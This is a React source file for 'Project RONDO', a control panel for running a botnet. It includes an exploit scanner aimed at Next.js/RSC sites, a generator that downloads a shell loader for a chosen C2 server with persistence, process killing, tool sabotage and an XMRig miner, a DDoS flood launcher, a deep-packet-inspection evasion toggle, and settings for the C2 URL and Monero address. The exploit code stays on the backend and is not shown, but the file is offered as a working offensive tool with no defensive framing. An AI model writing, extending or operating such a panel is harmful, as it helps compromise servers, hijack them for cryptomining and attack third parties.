import { useState, useEffect } from "react";
import { Skull, Target, Download, Server, ShieldAlert, Cpu, Terminal } from "lucide-react";
import { api } from "../api";
import clsx from "clsx";

export default function Rondo() {
    const [targetUrl, setTargetUrl] = useState("");
    const [c2Server, setC2Server] = useState("c2.rondo.io");
    const [loading, setLoading] = useState(false);
    const [scanResults, setScanResults] = useState<{ target: string, vulnerable: boolean }[]>([]);
    const [vulns, setVulns] = useState<string[]>([]);
    const [activeTab, setActiveTab] = useState("shotgun");
    const [gamingSpoof, setGamingSpoof] = useState(true);
    const [stats, setStats] = useState({ bots: 0, status: "", xmr_address: "", c2_url: "", nodes: [] });
    const [ddosTarget, setDdosTarget] = useState("");
    const [ddosMethod, setDdosMethod] = useState("HTTP_GET");
    const [xmrAddress, setXmrAddress] = useState("");
    const [c2Url, setC2Url] = useState("");

    useEffect(() => {
        fetchVulns();
        fetchStats();
        const interval = setInterval(fetchStats, 2500);
        return () => clearInterval(interval);
    }, []);

    const fetchStats = async () => {
        try {
            const res = await api.get("/rondo/stats");
            setStats(res.data);
            setXmrAddress(res.data.xmr_address);
            setC2Url(res.data.c2_url);
        } catch (err) {
            console.error(err);
        }
    };

    const handleSaveConfig = async () => {
        try {
            await api.post("/rondo/config", { xmr_address: xmrAddress, c2_url: c2Url });
            alert("Config Saved");
            fetchStats();
        } catch (err) {
            alert("Failed to save config");
        }
    };

    const fetchVulns = async () => {
        try {
            const res = await api.get("/rondo/shotgun");
            setVulns(res.data);
        } catch (err) {
            console.error(err);
        }
    };

    const handleScan = async () => {
        setLoading(true);
        try {
            const res = await api.post("/rondo/scan", { target: targetUrl });
            setScanResults([res.data, ...scanResults]);
        } catch (err) {
            alert("Scan Failed");
        } finally {
            setLoading(false);
        }
    };

    const handleDeploy = async () => {
        try {
            const res = await api.post("/rondo/deploy", { c2_server: c2Server });
            const blob = new Blob([res.data], { type: "text/plain" });
            const url = window.URL.createObjectURL(blob);
            const a = document.createElement("a");
            a.href = url;
            a.download = "rondo_loader.sh";
            a.click();
        } catch (err) {
            alert("Payload Generation Failed");
        }
    };

    return (
        <div className="space-y-8">
            <header>
                <div className="flex items-center space-x-3 text-red-600 mb-2">
                    <Skull size={32} />
                    <h2 className="text-3xl font-black tracking-tighter uppercase italic">Project RONDO</h2>
                </div>
                <p className="text-zinc-400 font-medium">The Exploit-Shotgun Approach. 90,000+ Servers. Total Resiliency.</p>
            </header>

            <div className="flex items-center justify-between border-b border-white/10">
                <div className="flex space-x-1">
                    <button onClick={() => setActiveTab("shotgun")} className={clsx("px-6 py-3 text-sm font-bold border-b-2 transition-colors", activeTab === "shotgun" ? "border-red-600 text-red-600" : "border-transparent text-zinc-500 hover:text-white")}>Exploit Shotgun</button>
                    <button onClick={() => setActiveTab("payload")} className={clsx("px-6 py-3 text-sm font-bold border-b-2 transition-colors", activeTab === "payload" ? "border-red-600 text-red-600" : "border-transparent text-zinc-500 hover:text-white")}>RondoDox Loader</button>
                    <button onClick={() => setActiveTab("botnet")} className={clsx("px-6 py-3 text-sm font-bold border-b-2 transition-colors", activeTab === "botnet" ? "border-red-600 text-red-600" : "border-transparent text-zinc-500 hover:text-white")}>Botnet Monitor</button>
                    <button onClick={() => setActiveTab("config")} className={clsx("px-6 py-3 text-sm font-bold border-b-2 transition-colors", activeTab === "config" ? "border-red-600 text-red-600" : "border-transparent text-zinc-500 hover:text-white")}>Config</button>
                </div>

                <div className="flex items-center space-x-4 pr-4">
                    <label className="flex items-center space-x-2 cursor-pointer group">
                        <span className="text-[10px] font-black text-zinc-500 group-hover:text-blue-500 transition-colors uppercase tracking-widest">Gaming Spoofing (DPI Evasion)</span>
                        <div
                            onClick={() => setGamingSpoof(!gamingSpoof)}
                            className={clsx("w-10 h-5 rounded-full relative transition-colors", gamingSpoof ? "bg-blue-600" : "bg-white/10")}
                        >
                            <div className={clsx("absolute top-1 w-3 h-3 rounded-full bg-white transition-all", gamingSpoof ? "left-6" : "left-1")} />
                        </div>
                    </label>
                </div>
            </div>

            <div className="grid grid-cols-1 lg:grid-cols-3 gap-8">
                <div className="lg:col-span-2 space-y-8">
                    {activeTab === "shotgun" ? (
                        <div className="bg-sidebar border border-white/5 rounded-xl p-8 space-y-6">
                            <div className="flex items-center justify-between mb-2">
                                <h3 className="text-lg font-bold flex items-center space-x-2">
                                    <Target className="text-red-500" size={20} />
                                    <span>React2Shell Scanner</span>
                                </h3>
                                <div className="text-[10px] bg-red-500/10 text-red-500 px-2 py-1 rounded font-black tracking-widest">NEXT.JS / RSC</div>
                            </div>

                            <div className="flex space-x-4">
                                <input
                                    type="text"
                                    placeholder="https://vulnerable-nextjs-app.com"
                                    className="flex-1 bg-[#0f0f14] border border-white/10 rounded-lg px-4 py-3 text-white focus:outline-none focus:border-red-500"
                                    value={targetUrl}
                                    onChange={(e) => setTargetUrl(e.target.value)}
                                />
                                <button
                                    onClick={handleScan}
                                    disabled={loading}
                                    className="px-8 bg-red-600 hover:bg-red-500 text-white font-black rounded-lg uppercase tracking-wider transition-colors disabled:opacity-50"
                                >
                                    {loading ? "Firing..." : "Fire Shotgun"}
                                </button>
                            </div>

                            <div className="space-y-4">
                                <label className="block text-xs font-bold text-zinc-500 uppercase tracking-widest">Active Scan Feed</label>
                                <div className="bg-[#0f0f14] border border-white/5 rounded-lg overflow-hidden divide-y divide-white/5">
                                    {scanResults.length === 0 ? (
                                        <div className="p-8 text-center text-zinc-600 italic">No targets acquired.</div>
                                    ) : (
                                        scanResults.map((res, i) => (
                                            <div key={i} className="p-4 flex justify-between items-center text-sm font-mono">
                                                <span className="text-zinc-400">{res.target}</span>
                                                {res.vulnerable ? (
                                                    <span className="text-red-500 font-bold flex items-center space-x-1 animate-pulse">
                                                        <ShieldAlert size={14} />
                                                        <span>VULNERABLE</span>
                                                    </span>
                                                ) : (
                                                    <span className="text-zinc-600">secure</span>
                                                )}
                                            </div>
                                        ))
                                    )}
                                </div>
                            </div>
                        </div>
                    ) : activeTab === "payload" ? (
                        <div className="bg-sidebar border border-white/5 rounded-xl p-8 space-y-6">
                            <h3 className="text-lg font-bold flex items-center space-x-2">
                                <Download className="text-blue-500" size={20} />
                                <span>Payload Generator</span>
                            </h3>

                            <div className="space-y-4">
                                <div>
                                    <label className="block text-xs font-bold text-zinc-500 uppercase tracking-widest mb-2">C2 Control Server</label>
                                    <input
                                        type="text"
                                        className="w-full bg-[#0f0f14] border border-white/10 rounded-lg px-4 py-3 text-white focus:outline-none focus:border-blue-500"
                                        value={c2Server}
                                        onChange={(e) => setC2Server(e.target.value)}
                                    />
                                </div>

                                <div className="bg-blue-500/5 border border-blue-500/20 p-6 rounded-lg space-y-4">
                                    <div className="flex items-center space-x-2 text-blue-500 font-bold mb-2 uppercase text-xs tracking-widest">
                                        <Server size={14} />
                                        <span>Injected Modules</span>
                                    </div>
                                    <ul className="text-xs text-zinc-400 space-y-2 font-mono">
                                        <li className="flex items-center space-x-2">
                                            <div className="w-1 h-1 bg-blue-500 rounded-full" />
                                            <span>SIGINT/SIGTERM Trap Layer</span>
                                        </li>
                                        <li className="flex items-center space-x-2">
                                            <div className="w-1 h-1 bg-blue-500 rounded-full" />
                                            <span>Tool Sabotage (Bin-Renaming)</span>
                                        </li>
                                        <li className="flex items-center space-x-2">
                                            <div className="w-1 h-1 bg-blue-500 rounded-full" />
                                            <span>Process Terminator (45s Sweep)</span>
                                        </li>
                                        <li className="flex items-center space-x-2">
                                            <div className="w-1 h-1 bg-blue-500 rounded-full" />
                                            <span>Persistence: rc.local + crontab</span>
                                        </li>
                                        <li className="flex items-center space-x-2">
                                            <div className="w-1 h-1 bg-blue-500 rounded-full" />
                                            <span>Monero Miner (XMRig)</span>
                                        </li>
                                    </ul>
                                </div>

                                <button
                                    onClick={handleDeploy}
                                    className="w-full h-14 bg-blue-600 hover:bg-blue-500 text-white font-black rounded-lg uppercase tracking-wider transition-colors flex items-center justify-center space-x-2"
                                >
                                    <Download size={20} />
                                    <span>Download Loader (rondo_loader.sh)</span>
                                </button>
                            </div>
                        </div>
                    ) : (
                        <div className="bg-sidebar border border-white/5 rounded-xl p-8 space-y-8">
                            <div className="grid grid-cols-2 gap-4">
                                <div className="p-6 bg-[#0f0f14] border border-white/5 rounded-xl">
                                    <div className="text-[10px] font-black text-zinc-500 uppercase tracking-widest mb-1">Active Bots</div>
                                    <div className="text-4xl font-black text-white font-mono">{stats.bots.toLocaleString()}</div>
                                </div>
                                <div className="p-6 bg-[#0f0f14] border border-white/5 rounded-xl">
                                    <div className="text-[10px] font-black text-zinc-500 uppercase tracking-widest mb-1">C2 Status</div>
                                    <div className="text-4xl font-black text-green-500 font-mono tracking-tighter">{stats.status}</div>
                                </div>
                            </div>

                            <div className="space-y-6">
                                <h4 className="text-sm font-bold flex items-center space-x-2">
                                    <ShieldAlert className="text-white" size={18} />
                                    <span>Rondo Flood Control (DDoS)</span>
                                </h4>

                                <div className="space-y-4">
                                    <input
                                        type="text"
                                        placeholder="Target IP or Domain (e.g., 1.2.3.4)"
                                        className="w-full bg-[#0f0f14] border border-white/10 rounded-lg px-4 py-3 text-white focus:outline-none focus:border-red-500"
                                        value={ddosTarget}
                                        onChange={(e) => setDdosTarget(e.target.value)}
                                    />
                                    <div className="grid grid-cols-3 gap-2">
                                        {["HTTP_GET", "TCP_SYN", "UDP_MIX"].map(m => (
                                            <button
                                                key={m}
                                                onClick={() => setDdosMethod(m)}
                                                className={clsx("py-2 rounded text-[10px] font-black transition-colors", ddosMethod === m ? "bg-red-600 text-white" : "bg-white/5 text-zinc-500 hover:text-white")}
                                            >
                                                {m}
                                            </button>
                                        ))}
                                    </div>
                                    <button
                                        onClick={async () => {
                                            await api.post("/rondo/ddos", { target: ddosTarget, method: ddosMethod });
                                            alert("Broadcast Sent");
                                        }}
                                        className="w-full h-12 border border-red-600/50 text-red-600 font-black rounded-lg uppercase tracking-widest hover:bg-red-600 hover:text-white transition-all"
                                    >
                                        Execute Global Flood
                                    </button>
                                </div>
                            </div>
                        </div>
                    )}
                </div>

                <div className="space-y-8">
                    {/* Botnet Stats / Sidebars */}
                    <div className="bg-sidebar border border-white/5 rounded-xl p-6">
                        <h4 className="text-xs font-black text-zinc-500 uppercase tracking-[0.2em] mb-4">Rondo Database</h4>
                        <div className="space-y-4">
                            {vulns.map((v, i) => (
                                <div key={i} className="flex items-start space-x-3 p-3 bg-[#0f0f14] rounded-lg border border-white/5">
                                    <Cpu className="text-zinc-600 mt-1 shrink-0" size={16} />
                                    <span className="text-[11px] text-zinc-300 leading-relaxed font-mono">{v}</span>
                                </div>
                            ))}
                        </div>
                    </div>

                    <div className="bg-red-600/5 border border-red-600/20 rounded-xl p-6">
                        <div className="flex items-center space-x-2 text-red-500 font-black text-xs uppercase mb-4 tracking-widest">
                            <Terminal size={14} />
                            <span>Live C2 Trace</span>
                        </div>
                        <div className="space-y-2 font-mono text-[10px]">
                            <div className="text-zinc-500 italic">Connecting to vanillabotnet@protonmail.com...</div>
                            <div className="text-zinc-400">RCV: /nuts/poop [MINER_OK]</div>
                            <div className="text-zinc-400">RCV: /nuts/bolts [HEALTH_CHECK]</div>
                            <div className="text-red-500 animate-pulse">DRP: /nuts/x86 [MIRAI_LOADED]</div>
                        </div>
                    </div>
                </div>
            </div>
        </div>
    );
}
